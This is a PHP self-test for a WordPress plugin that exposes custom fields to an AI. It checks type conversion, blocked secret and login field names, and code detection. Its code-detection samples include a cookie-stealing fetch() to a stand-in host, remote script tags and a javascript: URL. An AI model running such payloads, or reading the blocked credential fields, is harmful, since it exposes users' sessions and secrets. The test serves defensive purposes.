<?php
/**
 * YS MCP 1.6.0 自我測試：管理員在後台把其他自訂欄位開放給 AI。
 *
 * 用法：
 * - 本機：php tests/selftest-160-fields.php（只跑 A～E 純函式；F 以後要 WordPress，記 SKIP）
 * - 網站：wp eval-file <外掛目錄>/tests/selftest-160-fields.php --user=<管理員>
 * 涵蓋：
 * A 值的轉換：九種型別讀出來再寫回去，跟原來存的一模一樣；不合型別的拒收。
 * B 猜型別：看現有值猜型別、是／否的存法與日期格式；判斷不出來時不猜。
 * C 能不能開：受保護的鍵、金鑰名稱、金鑰值、登入與付款用的資料、別的來源已開放的、陣列與程式碼只能只讀、存法沒選、現有值對不上型別。
 * D 清單的清理：不合格的列丟掉、同一個鍵只留一筆、資料結構一律只讀。
 * E 單選的選項寫法；值像不像電話、Email。
 * F 掃描：只看最近 300 件、用 ID 查、_ 開頭預設不列、同鍵多筆與陣列認得出來、範例值。
 * G 後台存檔（AJAX）：權限、nonce、伺服器端重新檢查每一筆、整批不存、只動這一頁的列、稽核紀錄。
 * H 讀寫：fields-schema／fields-get／fields-update 每種型別寫完，資料庫裡的存法不變；只讀、遮蔽、不安全 HTML、圖片。
 * I 來源的優先順序與撞名。
 * J _ 開頭的鍵與使用者欄位的權限。
 * K 寫到一半失敗會還原；hash 跟著值與開放清單變。
 * L 批次匯入的 fields 用得到。
 * M 關掉開放後 AI 立刻看不到。
 * N 後台頁面：跳脫、個資範例遮蔽、已開放排前面、不能開的寫原因。
 * O 清理：測試內容、帳號、稽核與設定還原；不寫 wp_options、不留 transient。
 * 測具資料一律 ysmcp160 開頭。每項印 PASS／FAIL／SKIP；有 FAIL 以 1 結束。
 *
 * @package YangSheep\MCP
 */

if ( ! defined( 'ABSPATH' ) ) {
	if ( 'cli' !== PHP_SAPI ) {
		exit;
	}
	define( 'ABSPATH', __DIR__ . '/' );
	require_once __DIR__ . '/fixtures/i18n-stubs.php';
	require __DIR__ . '/fixtures/fields-160-stubs.php';
	spl_autoload_register(
		static function ( string $class ): void {
			$prefix = 'YangSheep\\MCP\\';
			if ( 0 === strncmp( $prefix, $class, strlen( $prefix ) ) ) {
				$file = dirname( __DIR__ ) . '/src/' . str_replace( '\\', '/', substr( $class, strlen( $prefix ) ) ) . '.php';
				if ( is_file( $file ) ) {
					require_once $file;
				}
			}
		}
	);
}

use YangSheep\MCP\Admin\YSAdminAjax;
use YangSheep\MCP\Admin\YSAdminMenu;
use YangSheep\MCP\Admin\YSFieldsPage;
use YangSheep\MCP\Database\YSSettings;
use YangSheep\MCP\Database\YSTableMaker;
use YangSheep\MCP\Database\YSUninstallCleaner;
use YangSheep\MCP\Fields\YSFieldRegistry;
use YangSheep\MCP\Fields\YSFieldScanner;
use YangSheep\MCP\Fields\YSOpenFieldCode;
use YangSheep\MCP\Fields\YSOpenFieldGuess;
use YangSheep\MCP\Fields\YSOpenFieldList;
use YangSheep\MCP\Fields\YSOpenFieldRules;
use YangSheep\MCP\Fields\YSOpenFieldValue;
use YangSheep\MCP\Tools\Core\YSFieldTools;
use YangSheep\MCP\Tools\Core\YSPostImportTools;
use YangSheep\MCP\Tools\Modules\YSModulePii;

$t_pass = 0;
$t_fail = 0;
$t_skip = 0;
$t_ok   = static function ( string $label, bool $ok, $why = '' ) use ( &$t_pass, &$t_fail ): void {
	$ok ? ++$t_pass : ++$t_fail;
	$why = is_string( $why ) ? $why : (string) json_encode( $why, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES | JSON_PARTIAL_OUTPUT_ON_ERROR );
	echo ( $ok ? 'PASS  ' : 'FAIL  ' ) . $label . ( $ok || '' === $why ? '' : '  (' . mb_substr( $why, 0, 900 ) . ')' ) . "\n";
};
$t_skipf = static function ( string $label, string $why ) use ( &$t_skip ): void {
	++$t_skip;
	echo "SKIP  {$label}（{$why}）\n";
};
$t_code = static fn( $v ): string => is_wp_error( $v ) ? (string) $v->get_error_code() : '';
$t_msg  = static fn( $v ): string => is_wp_error( $v ) ? $v->get_error_message() : '';

/* ───── A 值的轉換 ───── */

$t_row = static fn( string $type, string $format = '', array $options = [] ): array => [
	'key'     => 'k',
	'label'   => 'k',
	'type'    => $type,
	'format'  => $format,
	'access'  => 'write',
	'options' => $options,
];
$t_round = [
	// [ 說明, 欄位, 資料庫的值, 給 AI 的值, 另一個 AI 值, 它的存法 ]
	[ '文字', $t_row( 'text' ), '特價中', '特價中', '新品', '新品' ],
	[ '多行文字', $t_row( 'textarea' ), "一\n二", "一\n二", "三\n四", "三\n四" ],
	[ 'HTML', $t_row( 'wysiwyg' ), '<p>說明</p>', '<p>說明</p>', '<p>新的 <strong>說明</strong></p>', '<p>新的 <strong>說明</strong></p>' ],
	[ '數字（整數）', $t_row( 'number' ), '120', 120, 99, '99' ],
	[ '數字（小數）', $t_row( 'number' ), '12.5', 12.5, 0.1, '0.1' ],
	[ '是／否 yes／no', $t_row( 'boolean', 'yes|no' ), 'yes', true, false, 'no' ],
	[ '是／否 1／0', $t_row( 'boolean', '1|0' ), '0', false, true, '1' ],
	[ '是／否 on／空白', $t_row( 'boolean', 'on|' ), 'on', true, false, '' ],
	[ '是／否 1／空白', $t_row( 'boolean', '1|' ), '1', true, false, '' ],
	[ '是／否 true／false', $t_row( 'boolean', 'true|false' ), 'false', false, true, 'true' ],
	[ '單選', $t_row( 'select', '', [ 'r' => '紅', '1' => '一號' ] ), 'r', 'r', '1', '1' ],
	[ '日期 YYYY-MM-DD', $t_row( 'date', 'Y-m-d' ), '2026-01-05', '2026-01-05', '2026-12-31', '2026-12-31' ],
	[ '日期 YYYYMMDD', $t_row( 'date', 'Ymd' ), '20260105', '2026-01-05', '2026-12-31', '20261231' ],
	[ '日期 DD/MM/YYYY', $t_row( 'date', 'd/m/Y' ), '05/01/2026', '2026-01-05', '2026-12-31', '31/12/2026' ],
	[ '日期 MM/DD/YYYY', $t_row( 'date', 'm/d/Y' ), '01/05/2026', '2026-01-05', '2026-12-31', '12/31/2026' ],
	[ '網址', $t_row( 'url' ), 'https://example.test/a?b=1', 'https://example.test/a?b=1', '/shop/', '/shop/' ],
];
foreach ( $t_round as [ $t_name, $t_field, $t_stored, $t_ai, $t_new, $t_want ] ) {
	$got  = YSOpenFieldValue::to_ai( $t_field, $t_stored );
	$back = YSOpenFieldValue::to_store( $t_field, $got );
	$new  = YSOpenFieldValue::to_store( $t_field, $t_new );
	$t_ok( "[A] {$t_name}：讀出來、寫回去跟原來一樣，新值照原來的存法", $t_ai === $got && $t_stored === $back && $t_want === $new, [ $got, is_wp_error( $back ) ? $t_msg( $back ) : $back, is_wp_error( $new ) ? $t_msg( $new ) : $new ] );
}
$t_bad = [
	[ '數字不收文字', $t_row( 'number' ), 'abc' ],
	[ '數字不收陣列', $t_row( 'number' ), [ 1 ] ],
	[ '是／否不收別的字', $t_row( 'boolean', 'yes|no' ), 'maybe' ],
	[ '是／否不收空字串', $t_row( 'boolean', 'yes|no' ), '' ],
	[ '單選不收選項以外的', $t_row( 'select', '', [ 'r' => '紅' ] ), 'b' ],
	[ '日期不收不存在的日子', $t_row( 'date', 'Ymd' ), '2026-02-30' ],
	[ '日期不收別的寫法', $t_row( 'date', 'Ymd' ), '2026/02/03' ],
	[ '網址不收 javascript:', $t_row( 'url' ), 'javascript:alert(1)' ],
	[ '文字不收陣列', $t_row( 'text' ), [ 'a' ] ],
	[ '文字不收真假值', $t_row( 'text' ), true ],
	[ '文字太長', $t_row( 'text' ), str_repeat( '長', 1001 ) ],
	[ '圖片不收網址', $t_row( 'image' ), 'https://example.test/a.jpg' ],
	[ '資料結構不能寫', $t_row( 'json' ), 'a' ],
];
foreach ( $t_bad as [ $t_name, $t_field, $t_value ] ) {
	$got = YSOpenFieldValue::to_store( $t_field, $t_value );
	$t_ok( "[A] {$t_name}", 'ys_mcp_fields_invalid' === $t_code( $got ), is_wp_error( $got ) ? $t_code( $got ) : $got );
}
foreach ( [ '序列化物件' => 'O:8:"stdClass":1:{s:1:"a";i:1;}', '序列化陣列' => 'a:1:{i:0;s:1:"x";}', 'JSON 物件' => '{"a":1}', 'JSON 空陣列' => '[]', '金鑰' => 'sk_live_a1B2a1B2a1B2a1B2a1B2' ] as $t_name => $t_value ) {
	$got = array_map( static fn( string $type ) => $t_code( YSOpenFieldValue::to_store( $t_row( $type ), $t_value ) ), [ 'text', 'textarea', 'wysiwyg' ] );
	$t_ok( "[A] 文字、多行文字、HTML 都不收{$t_name}（存了之後就改不回來）", array_fill( 0, 3, 'ys_mcp_fields_invalid' ) === $got, $got );
}
foreach ( [ '{折扣} 說明', '[新品] 標題', '[gallery ids="1,2"]', '<p>x</p>', '第 1 批：{A}、{B}' ] as $t_value ) {
	$t_ok( '[A] 一般文字照收：' . $t_value, $t_value === YSOpenFieldValue::to_store( $t_row( 'text' ), $t_value ) );
}
$t_ok( '[A] 是／否：網站自己的存法也收（匯入檔常照抄）', 'yes' === YSOpenFieldValue::to_store( $t_row( 'boolean', 'yes|no' ), 'yes' ) && 'no' === YSOpenFieldValue::to_store( $t_row( 'boolean', 'yes|no' ), '0' ) && '' === YSOpenFieldValue::to_store( $t_row( 'boolean', 'on|' ), 'false' ) );
$t_ok( '[A] 是／否：沒存過或空白讀成否；認不得的值原樣給', false === YSOpenFieldValue::to_ai( $t_row( 'boolean', 'yes|no' ), '' ) && '也許' === YSOpenFieldValue::to_ai( $t_row( 'boolean', 'yes|no' ), '也許' ) );
$t_ok( '[A] 數字：0 開頭、逗號、太長的原樣給，不改掉', '0912' === YSOpenFieldValue::to_ai( $t_row( 'number' ), '0912' ) && '1,200' === YSOpenFieldValue::to_ai( $t_row( 'number' ), '1,200' ) && '100.00' === YSOpenFieldValue::to_ai( $t_row( 'number' ), '100.00' ) && '12345678901234567890' === YSOpenFieldValue::to_ai( $t_row( 'number' ), '12345678901234567890' ) );
$t_ok( '[A] 日期：格式對不上的原樣給', '下週三' === YSOpenFieldValue::to_ai( $t_row( 'date', 'Ymd' ), '下週三' ) && '20261340' === YSOpenFieldValue::to_ai( $t_row( 'date', 'Ymd' ), '20261340' ) );
$t_ok( '[A] 清成空白：日期、數字、網址、單選都可以存空字串', '' === YSOpenFieldValue::to_store( $t_row( 'date', 'Ymd' ), '' ) && '' === YSOpenFieldValue::to_store( $t_row( 'number' ), '' ) && '' === YSOpenFieldValue::to_store( $t_row( 'url' ), '' ) && '' === YSOpenFieldValue::to_store( $t_row( 'select', '', [ 'r' => '紅' ] ), '' ) );
$t_ok( '[A] 沒有這個欄位時給 null', null === YSOpenFieldValue::to_ai( $t_row( 'text' ), null ) && null === YSOpenFieldValue::to_ai( $t_row( 'boolean', 'yes|no' ), null ) );
$t_struct = [ [ 'a' => 1 ], (object) [ 'a' => 1 ], '{"a":1}', ' [1,2]', 'a:1:{i:0;s:1:"x";}', 'O:8:"stdClass":0:{}', 'a:1:{i:0;s:9:"x";}' ];
$t_ok( '[A] 陣列、物件、JSON、序列化（含壞掉的）都認得是資料結構', [] === array_filter( $t_struct, static fn( $v ): bool => ! YSOpenFieldValue::is_structure( $v ) ) );
$t_ok( '[A] 一般文字、短代碼、有括號的句子不是資料結構', [] === array_filter( [ '特價', '[gallery ids="1,2"]', '{折扣} 說明', '123', '', '1', null ], static fn( $v ): bool => YSOpenFieldValue::is_structure( $v ) ) );
$t_ok( '[A] 太長只看得到開頭時，{ 或 [ 或序列化開頭就當資料結構', YSOpenFieldValue::is_structure( '{"a":"' . str_repeat( 'x', 50 ), true ) && YSOpenFieldValue::is_structure( 'a:9:{i:0;s:3000:"', true ) && ! YSOpenFieldValue::is_structure( '<p>很長的說明', true ) );

/* ───── B 猜型別 ───── */

$t_guess = static function ( array $values, string $type, string $format = '' ) use ( $t_ok ): void {
	$count = [];
	foreach ( $values as $v ) {
		$count[ $v ] = ( $count[ $v ] ?? 0 ) + 1;
	}
	$got = YSOpenFieldGuess::guess( $count );
	$t_ok( '[B] ' . implode( '、', array_map( static fn( $v ): string => '' === (string) $v ? '（空白）' : mb_substr( str_replace( "\n", '\n', (string) $v ), 0, 20 ), array_slice( array_keys( $count ), 0, 4 ) ) ) . ' → ' . $type . ( '' !== $format ? '（' . $format . '）' : '' ), $type === $got['type'] && $format === $got['format'], $got );
};
$t_guess( [ 'yes', 'no', 'yes' ], 'boolean', 'yes|no' );
$t_guess( [ 'yes', 'no', '' ], 'boolean', 'yes|no' );
$t_guess( [ '1', '0' ], 'boolean', '1|0' );
$t_guess( [ 'on', '' ], 'boolean', 'on|' );
$t_guess( [ '1', '' ], 'boolean', '1|' );
$t_guess( [ 'yes' ], 'boolean' );
$t_guess( [ '1' ], 'boolean' );
$t_guess( [ '0' ], 'number' );
$t_guess( [ '120', '99.5', '0' ], 'number' );
$t_guess( [ '0912345678', '0922333444' ], 'text' );
$t_guess( [ '2026-01-05', '2026-12-31' ], 'date', 'Y-m-d' );
$t_guess( [ '20260105', '20261231' ], 'date', 'Ymd' );
$t_guess( [ '31/12/2026', '05/01/2026' ], 'date', 'd/m/Y' );
$t_guess( [ '12/31/2026', '01/05/2026' ], 'date', 'm/d/Y' );
$t_guess( [ '05/01/2026', '03/02/2026' ], 'date' );
$t_guess( [ '2026-01-05 10:00:00' ], 'text' );
$t_guess( [ 'https://example.test/a', 'http://example.test/b' ], 'url' );
$t_guess( [ '<p>說明</p>', '一般文字' ], 'wysiwyg' );
$t_guess( [ "第一行\n第二行" ], 'textarea' );
$t_guess( [ '特價', '新品' ], 'text' );
$t_guess( array_fill( 0, 12, '180 天' ), 'text' ); // 每一件都一樣，看不出有哪些選項。
$t_guess( array_merge( array_fill( 0, 6, 'S|小' ), array_fill( 0, 6, 'M' ) ), 'text' ); // 選項一行寫「值|名稱」，值裡有 | 會被切開。
$t_guess( array_merge( array_fill( 0, 6, 'S｜小' ), array_fill( 0, 6, 'M' ) ), 'text' );
$t_guess( array_merge( array_fill( 0, 6, ' S' ), array_fill( 0, 6, 'M' ) ), 'text' ); // 前後的空白存選項時會去掉。
$t_guess( [ '' ], 'text' );
$t_guess( [], 'text' );
$got = YSOpenFieldGuess::guess( [ '冷藏' => 6, '常溫' => 5, '' => 2 ] );
$t_ok( '[B] 一直重複的幾個短字 → 單選，選項照現有值', 'select' === $got['type'] && [ '冷藏' => '冷藏', '常溫' => '常溫' ] === $got['options'], $got );

/* ───── C 能不能開 ───── */

foreach ( [ '_price', '_ys_mcp_x', 'rank_math_title', '_elementor_data', 'wp_capabilities', 'abc_user_level', 'my_api_key', 'line_channel_secret', 'smtp_password', 'fm_key', '_two_factor_totp_key', '_new_email', 'google_authenticator_code', '', ' note', "a\nb", str_repeat( 'a', 192 ), "\xff\xfe" ] as $t_key ) {
	$t_ok( '[C] 不能開：' . mb_substr( (string) json_encode( $t_key, JSON_UNESCAPED_UNICODE | JSON_PARTIAL_OUTPUT_ON_ERROR ), 0, 40 ), '' !== YSOpenFieldRules::blocked( $t_key ) );
}
foreach ( [ 'backup_code', 'backupCodes', 'defenderBackupCode', 'recoveryCodes', 'totpKey', 'user_2FA_on', 'resetKey', 'reset_code', 'activation_code', 'activation_link', 'login_code', 'login_url', 'pkg_autologin_code', 'auto_login_url', 'magic_login_url', 'magicLink', 'one_time_code', 'onetime_code', 'sms_code', 'verify_code', 'confirmation_code', 'two_step_code', 'card_key', '_tappay_card_key' ] as $t_key ) {
	$t_ok( '[C] 登入驗證與付款用的不能開：' . $t_key, '登入驗證或付款用的資料。' === YSOpenFieldRules::blocked( $t_key ), YSOpenFieldRules::blocked( $t_key ) );
}
foreach ( [ 'abcuser_level', 'abccapabilities', 'abc_user_level', 'abcuser-settings' ] as $t_key ) {
	$t_ok( '[C] 使用者的角色與等級不能開，不管資料表前綴怎麼取：' . $t_key, '' !== YSOpenFieldRules::blocked( $t_key ) );
}
$t_ok( '[C] 商品變體的 attribute_* 不能開；別的內容類型可以', 'WooCommerce 內部用的資料。' === YSOpenFieldRules::blocked( 'attribute_pa_color', 'product_variation' ) && '' !== YSOpenFieldRules::blocked( 'Attribute_size', 'product_variation' ) && '' === YSOpenFieldRules::blocked( 'attribute_pa_color', 'product' ) && '' === YSOpenFieldRules::blocked( 'attribute_pa_color' ) && '' === YSOpenFieldRules::blocked( 'my_attribute_x', 'product_variation' ) );
foreach ( [ 'price_note', '_my_plugin_flag', '保固說明', 'my field', 'token_limit', 'footprint', 'a.b-c', 'last_login', 'login_count', 'product_code', 'postal_code', 'coupon_code', 'discount_code', 'post_code', 'postcode', 'billing_postcode', 'page_code', 'level', 'user_levels' ] as $t_key ) {
	$t_ok( '[C] 可以開：' . $t_key, '' === YSOpenFieldRules::blocked( $t_key ), YSOpenFieldRules::blocked( $t_key ) );
}
$t_ok( '[C] 不能開的原因是給管理員看的一句話，沒有叫他用工具、沒有程式用語', [] === array_filter( [ '_price', 'rank_math_title', '_elementor_data', '_edit_lock', 'my_api_key', '_new_email' ], static fn( string $k ): bool => 1 === preg_match( '/工具|compute|props|（|，/u', YSOpenFieldRules::blocked( $k ) ) || '。' !== mb_substr( YSOpenFieldRules::blocked( $k ), -1 ) ), YSOpenFieldRules::blocked( '_price' ) );
$t_found = static fn( array $over = [] ): array => $over + [
	'count'     => 3,
	'values'    => [ '特價' => 2, '新品' => 1 ],
	'structure' => false,
	'multiple'  => false,
	'secret'    => false,
	'code'      => false,
];
$t_in = static fn( array $over = [] ): array => $over + [
	'key'     => 'price_note',
	'label'   => '價格備註',
	'type'    => 'text',
	'format'  => '',
	'access'  => 'write',
	'options' => [],
];
$got = YSOpenFieldRules::check( $t_in(), $t_found(), '', null );
$t_ok( '[C] 正常的一筆：照填的存', is_array( $got ) && [ 'price_note', '價格備註', 'text', 'write' ] === [ $got['key'], $got['label'], $got['type'], $got['access'] ], is_wp_error( $got ) ? $t_msg( $got ) : $got );
$got = YSOpenFieldRules::check( $t_in( [ 'label' => ' ' ] ), $t_found(), '', null );
$t_ok( '[C] 沒取名字就用鍵', is_array( $got ) && 'price_note' === $got['label'] );
$t_no = [
	'受保護的鍵'             => [ $t_in( [ 'key' => '_price' ] ), $t_found(), '' ],
	'金鑰名稱'               => [ $t_in( [ 'key' => 'line_channel_secret' ] ), $t_found(), '' ],
	'裡面存的是金鑰'         => [ $t_in(), $t_found( [ 'secret' => true ] ), '' ],
	'別的來源已開放'         => [ $t_in(), $t_found(), 'ACF' ],
	'網站上沒有這個欄位'     => [ $t_in(), null, '' ],
	'陣列不能開可改'         => [ $t_in(), $t_found( [ 'structure' => true ] ), '' ],
	'同鍵多筆不能開可改'     => [ $t_in(), $t_found( [ 'multiple' => true ] ), '' ],
	'鍵名是程式碼不能開可改' => [ $t_in( [ 'key' => 'custom_css' ] ), $t_found(), '' ],
	'存的是程式碼不能開可改' => [ $t_in(), $t_found( [ 'code' => true ] ), '' ],
	'不認得的型別'           => [ $t_in( [ 'type' => 'repeater' ] ), $t_found(), '' ],
	'不認得的權限'           => [ $t_in( [ 'access' => 'all' ] ), $t_found(), '' ],
	'是／否沒選存法'         => [ $t_in( [ 'type' => 'boolean' ] ), $t_found( [ 'values' => [ 'yes' => 3 ] ] ), '' ],
	'日期沒選格式'           => [ $t_in( [ 'type' => 'date' ] ), $t_found( [ 'values' => [ '05/01/2026' => 3 ] ] ), '' ],
	'日期用了是／否的存法'   => [ $t_in( [ 'type' => 'date', 'format' => 'yes|no' ] ), $t_found( [ 'values' => [ '20260105' => 3 ] ] ), '' ],
	'單選沒填選項'           => [ $t_in( [ 'type' => 'select' ] ), $t_found(), '' ],
	'現有值沒有一個是數字'   => [ $t_in( [ 'type' => 'number' ] ), $t_found(), '' ],
	'現有值沒有一個是這存法' => [ $t_in( [ 'type' => 'boolean', 'format' => '1|0' ] ), $t_found(), '' ],
	'現有值沒有一個在選項裡' => [ $t_in( [ 'type' => 'select', 'options' => [ 'x' => 'x' ] ] ), $t_found(), '' ],
];
foreach ( $t_no as $t_name => [ $t_input, $t_stats, $t_source ] ) {
	$got = YSOpenFieldRules::check( $t_input, $t_stats, $t_source, null );
	$t_ok( '[C] 拒收：' . $t_name . '（訊息有寫是哪個欄位）', 'ys_mcp_open_field_invalid' === $t_code( $got ) && false !== strpos( $t_msg( $got ), $t_input['key'] ), is_wp_error( $got ) ? $t_msg( $got ) : $got );
}
$got = YSOpenFieldRules::check( $t_in( [ 'access' => 'read' ] ), $t_found( [ 'structure' => true ] ), '', null );
$t_ok( '[C] 陣列可以開只讀，型別固定是資料結構', is_array( $got ) && 'json' === $got['type'] && 'read' === $got['access'], is_wp_error( $got ) ? $t_msg( $got ) : $got );
$got = YSOpenFieldRules::check( $t_in( [ 'key' => 'attribute_pa_color' ] ), $t_found(), '', null, 'product_variation' );
$t_ok( '[C] 拒收：商品變體的 attribute_*', 'ys_mcp_open_field_invalid' === $t_code( $got ) );
foreach ( [ '鍵名' => [ [ 'key' => 'custom_css', 'type' => 'textarea' ], [] ], '現有的值' => [ [ 'type' => 'textarea' ], [ 'code' => true ] ] ] as $t_name => [ $t_over, $t_more ] ) {
	$got = YSOpenFieldRules::check( $t_in( [ 'access' => 'read' ] + $t_over ), $t_found( $t_more ), '', null );
	$t_ok( "[C] {$t_name}是程式碼：可以開只讀，型別照選", is_array( $got ) && 'read' === $got['access'] && 'textarea' === $got['type'], is_wp_error( $got ) ? $t_msg( $got ) : $got );
	$t_ok( "[C] {$t_name}是程式碼：不能開可改的訊息寫原因", false !== strpos( $t_msg( YSOpenFieldRules::check( $t_in( $t_over ), $t_found( $t_more ), '', null ) ), '程式碼，只能開只讀' ) );
}
foreach ( [ 'custom_css', 'customCSS', 'customCSSCode', '_wpb_post_custom_js_header', '_wpb_shortcodes_custom_css', 'page-css', 'my js', 'header_scripts', 'footerScript', 'insert_javascript', 'php_snippet', 'custom_code', 'headerCode', 'footer-code', 'head_code', 'inline_code', 'extra_codes', 'JS' ] as $t_key ) {
	$t_ok( '[C] 鍵名是程式碼：' . $t_key, YSOpenFieldCode::is_name( $t_key ) );
}
foreach ( [ 'post_code', 'postcode', 'billing_postcode', 'page_code', 'product_code', 'code', 'country_code', 'shortcode', 'my_shortcodes', 'description', 'subscription', 'transcript', 'jsmith_note', 'cssa', 'header_text', 'custom_text', '保固說明' ] as $t_key ) {
	$t_ok( '[C] 鍵名不是程式碼：' . $t_key, ! YSOpenFieldCode::is_name( $t_key ) );
}
foreach ( [
	'<p>x</p><script src="//a.test/x.js"></script>',
	'<STYLE>.a{}</STYLE>',
	'<?php echo 1;',
	'console.log(1)',
	'fetch("//a.test/?c="+document.cookie)',
	"var a = 1;\nb();",
	'(function(){ a(); })();',
	'jQuery(function($){ $(".a").hide(); });',
	'$(".a").hide()',
	'document.querySelector(".a").remove()',
	"window.dataLayer = window.dataLayer || [];",
	'window.addEventListener("load", () => { a(); });',
	'.a{color:red}',
	"body .b,\n#c {\n\tmargin: 0 auto;\n}",
	'@media (max-width: 600px) { .a { display: none; } }',
	':root { --brand: #fff; }',
	'@import url("//a.test/x.css");',
] as $t_value ) {
	$t_ok( '[C] 值是程式碼：' . str_replace( [ "\n", "\t" ], ' ', mb_substr( $t_value, 0, 40 ) ), YSOpenFieldCode::is_value( $t_value ) );
}
foreach ( [
	'特價中', '[新品] 標題', '{折扣} 說明', '第 1 批：{A}；第 2 批：{B}', '{{name}} 您好', '{product_name}: 現貨', '[gallery ids="1,2"]', '[vc_row css=".vc_custom_1{margin-top: 10px !important;}"]x[/vc_row]', '看這裡 [box style="a{color: red}"]', 'abc [box style="a{color: red}"]',
	'<p style="color:red;">來自台東的小農</p><a href="https://example.test/?a=1&b=2">看更多</a>', '<div class="a"><img src="/a.jpg" alt="x"></div>', "<p>教學</p>\n<pre>\nconsole.log(1)\n</pre>",
	'請參考 document.pdf (2MB)', '開窗 window.open 的說明', 'A => B', '容量：500ml；重量：1kg', '價格 $(100)', '2026/01/05 10:00', '尺寸 {S: 1}', 'Let it be = 專輯名稱', 'The function of this product (see manual)',
	'https://example.test/a.js?x=1', "第一行\n第二行：說明;\n第三行", '',
] as $t_value ) {
	$t_ok( '[C] 值不是程式碼：' . str_replace( "\n", ' ', mb_substr( $t_value, 0, 40 ) ), ! YSOpenFieldCode::is_value( $t_value ) );
}
$got = YSOpenFieldRules::check( $t_in( [ 'label' => '新名稱' ] ), null, '', $t_in() );
$t_ok( '[C] 已開放的欄位最近 300 件都沒有時，照樣能改名稱', is_array( $got ) && '新名稱' === $got['label'], is_wp_error( $got ) ? $t_msg( $got ) : $got );
$t_ok( '[C] 單一物件：陣列、多筆、金鑰不能寫；一般值、沒有值可以', '' !== YSOpenFieldRules::object_problem( 'k', [ [ 'a' => 1 ] ] ) && '' !== YSOpenFieldRules::object_problem( 'k', [ '{"a":1}' ] ) && '' !== YSOpenFieldRules::object_problem( 'k', [ 'a', 'b' ] ) && '' !== YSOpenFieldRules::object_problem( 'k', [ 'sk_live_' . str_repeat( 'a1', 12 ) ] ) && '' === YSOpenFieldRules::object_problem( 'k', [ '特價' ] ) && '' === YSOpenFieldRules::object_problem( 'k', [] ) );

/* ───── D 清單的清理 ───── */

$t_list = YSOpenFieldList::normalize(
	[
		[ 'object_type' => 'post', 'subtype' => 'post' ] + $t_in(),
		[ 'object_type' => 'post', 'subtype' => 'post' ] + $t_in( [ 'label' => '重複' ] ),
		[ 'object_type' => 'post', 'subtype' => 'page' ] + $t_in(),
		[ 'object_type' => 'option', 'subtype' => 'x' ] + $t_in(),
		[ 'object_type' => 'post', 'subtype' => 'post' ] + $t_in( [ 'key' => 'b', 'type' => 'boolean' ] ),
		[ 'object_type' => 'post', 'subtype' => 'post' ] + $t_in( [ 'key' => 'c', 'type' => 'select' ] ),
		[ 'object_type' => 'post', 'subtype' => 'post' ] + $t_in( [ 'key' => 'd', 'type' => 'json' ] ),
		[ 'object_type' => 'user', 'subtype' => '' ] + $t_in( [ 'key' => 'e', 'access' => 'admin' ] ),
		[ 'object_type' => 'user', 'subtype' => '' ] + $t_in( [ 'key' => 'f', 'extra' => 'x' ] ),
		'壞的',
	]
);
$t_ok( '[D] 不合格的丟掉、重複的只留第一筆、多的鍵不留', [ 'post/post/price_note', 'post/page/price_note', 'post/post/d', 'user//f' ] === array_map( static fn( array $r ): string => $r['object_type'] . '/' . $r['subtype'] . '/' . $r['key'], $t_list ) && '價格備註' === $t_list[0]['label'] && ! isset( $t_list[3]['extra'] ), $t_list );
$t_ok( '[D] 資料結構一律只讀', 'read' === ( $t_list[2]['access'] ?? '' ) );
$t_css = YSOpenFieldList::normalize( [ [ 'object_type' => 'post', 'subtype' => 'post' ] + $t_in( [ 'key' => 'custom_css' ] ) ] );
$t_ok( '[D] 鍵名是程式碼的一律只讀（直接改設定表也一樣）', 'read' === ( $t_css[0]['access'] ?? '' ), $t_css );
$t_ok( '[D] 不是陣列就是空的', [] === YSOpenFieldList::normalize( 'x' ) && [] === YSOpenFieldList::normalize( null ) );

/* ───── E 選項寫法 ───── */

$t_ok( '[E] 一行一個；有 | 時前面是值、後面是名稱；空行、重複略過', [ 'r' => '紅色', '藍' => '藍', '1' => '一號' ] === YSOpenFieldRules::parse_options( "r | 紅色\n藍\r\n\n1｜一號\nr|重複" ), YSOpenFieldRules::parse_options( "r | 紅色\n藍\r\n\n1｜一號\nr|重複" ) );

foreach ( [ '0912345678', '0912-345-678', '+886 912 345 678', '886912345678', '02-2345-6789', '(02)2345-6789', '02 23456789', '03-123-4567', '037-123456', '049-2123456', 'a@b.com', '王小明 0912345678', 'Wang <wang.x+1@mail.example.test>' ] as $t_value ) {
	$t_ok( '[E] 像電話或 Email：' . $t_value, YSModulePii::has_contact( $t_value ) );
}
foreach ( [ '王小明', '2026-01-05', '05032026', '20260105', '4710123456789', '0471012345678', '12345678', 'NT$1,200', '@brand', 'a@b', '10:30-12:00', '#0912', '0.12345678', 'logo@2x.png', '2026-02-0123456789', '' ] as $t_value ) {
	$t_ok( '[E] 不像電話或 Email：' . $t_value, ! YSModulePii::has_contact( $t_value ) );
}

if ( ! function_exists( 'get_post_meta' ) ) {
	foreach ( [ 'F 掃描', 'G 後台存檔', 'H 讀寫', 'I 優先順序', 'J 權限', 'K 還原與 hash', 'L 批次匯入', 'M 關掉', 'N 後台頁面', 'O 清理' ] as $t_part ) {
		$t_skipf( '[' . $t_part[0] . '] ' . substr( $t_part, 2 ), '要在 WordPress 裡跑' );
	}
	echo "\nPASS={$t_pass} FAIL={$t_fail} SKIP={$t_skip}\n";
	exit( $t_fail > 0 ? 1 : 0 );
}

require __DIR__ . '/fixtures/fields-160-site.php';

echo "\nPASS={$t_pass} FAIL={$t_fail} SKIP={$t_skip}\n";
if ( $t_fail > 0 ) {
	exit( 1 );
}
